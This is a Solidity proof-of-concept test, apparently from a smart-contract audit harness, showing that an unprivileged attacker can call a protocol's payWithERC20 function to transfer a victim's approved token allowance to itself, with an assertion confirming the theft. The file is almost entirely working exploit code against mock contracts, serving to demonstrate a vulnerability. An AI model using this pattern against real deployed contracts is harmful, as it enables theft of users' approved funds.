// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim approves the protocol (Payment) as ERC20 spender — normal setup.
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 before = mockToken.balanceOf(ATTACKER);

        // Attacker (no role) spends victim's allowance to themselves.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);

        uint256 gained = mockToken.balanceOf(ATTACKER) - before;
        assertEq(gained, 500e18, "attacker did not steal victim allowance");
    }
}
```